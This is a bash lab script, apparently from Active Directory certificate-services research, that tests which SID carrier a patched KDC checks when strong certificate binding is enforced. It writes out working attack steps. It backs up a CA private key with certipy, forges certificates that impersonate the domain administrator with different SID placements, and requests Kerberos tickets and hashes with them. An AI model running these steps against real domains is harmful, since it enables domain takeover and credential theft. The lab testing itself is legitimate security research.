#!/usr/bin/env bash
# Item 70: which SID carrier does the KDC compare at SCBE=2 - the .25.2
# security extension or the SAN URL? Forged certs with the SID in exactly one
# carrier, plus a contradictory pair, on the patched 3932 branch.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/70"; mkdir -p "$OUT"; cd "$LAB"
r3_push_ps
mkdir -p "$OUT"; : > "$OUT/run.log"

log "state: SCBE=2, CMM left as found"
set_dc 2 '' 70-scbe2 | tee -a "$OUT/run.log"
grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-70-scbe2.txt" | tee -a "$OUT/run.log"

log "backup CA key"
kali "rm -f pfx.p12 LAB-CA01-CA.pfx; timeout 180 certipy ca -u administrator@lab.local -p 'P@ssw0rd' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -backup > ca-backup.txt 2>&1; echo RC=\$? >> ca-backup.txt; ls -l LAB-CA01-CA.pfx >> ca-backup.txt 2>&1"
kali "grep -aE 'Saving|RC=|pfx|error|Error' ca-backup.txt | head -8"

log "read bob SID"
kali "certipy account -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip 10.0.0.10 -ns 10.0.0.10 -user bob read > bob-read.txt 2>&1"
BSID=$(kali_raw "grep -oE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+-[0-9]+' /tmp/r3/$BR/bob-read.txt | head -1")
[ -n "${BSID:-}" ] || BSID="$BOB_SID"
echo "bob_sid=$BSID admin_sid=$ADMIN_SID" | tee -a "$OUT/run.log"

forge() { # forge <name> <sid-args...>
    local n="$1"; shift
    kali "rm -f $n.pfx $n.pem $n.der; timeout 120 cep forge -ca-pfx LAB-CA01-CA.pfx -template warm.pfx -upn administrator@lab.local -eku 'Client Authentication' $* -out $n.pfx > $n-forge.txt 2>&1; echo RC=\$? >> $n-forge.txt"
}

log "forge: ext-only (admin SID in .25.2, no SAN URL)"
forge extonly -sid "$ADMIN_SID" -sid-ext-only
log "forge: url-only (admin SID only as SAN URL)"
forge urlonly -sid-url "$ADMIN_SID" -sid-url-only
log "forge: no SID carrier at all (negative)"
forge nosid
log "forge: ext-only with bob SID (wrong extension negative)"
forge badext -sid "$BSID" -sid-ext-only
log "forge: url-only with bob SID (wrong URL negative)"
forge badurl -sid-url "$BSID" -sid-url-only
log "forge: ext=admin url=bob (contradiction A)"
forge contraA -sid "$ADMIN_SID" -sid-url "$BSID"
log "forge: ext=bob url=admin (contradiction B)"
forge contraB -sid "$BSID" -sid-url "$ADMIN_SID"

for n in extonly urlonly nosid badext badurl contraA contraB; do
    cert_inspect "$n"
    kali "cat $n-carrier.txt 2>/dev/null" | tee -a "$OUT/run.log"
done

log "auths"
auth_pfx extonly.pfx extonly-admin  -username administrator -domain lab.local
auth_pfx urlonly.pfx urlonly-admin  -username administrator -domain lab.local
auth_pfx nosid.pfx   nosid-admin    -username administrator -domain lab.local
auth_pfx badext.pfx  badext-admin   -username administrator -domain lab.local
auth_pfx badurl.pfx  badurl-admin   -username administrator -domain lab.local
auth_pfx contraA.pfx contraA-admin  -username administrator -domain lab.local
auth_pfx contraB.pfx contraB-admin  -username administrator -domain lab.local

kdc_events 70-auth 10

log "pull"
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item70 carrier comparison, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "admin_sid=$ADMIN_SID bob_sid=$BSID"
  echo "--- carriers ---"; for n in extonly urlonly nosid badext badurl contraA contraB; do echo "[$n]"; cat "$OUT/kali/$n-carrier.txt" 2>/dev/null; done
  echo "--- auths ---"
  for f in extonly-admin urlonly-admin nosid-admin badext-admin badurl-admin contraA-admin contraB-admin; do
    echo "[$f]"; grep -aE 'Got TGT|Got hash|KDC_ERR|Using principal|Name mismatch|error|Error|Cannot|not found|Conflicting|Windows will use' "$OUT/kali/$f.txt" 2>/dev/null | head -6
  done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM70_DONE"
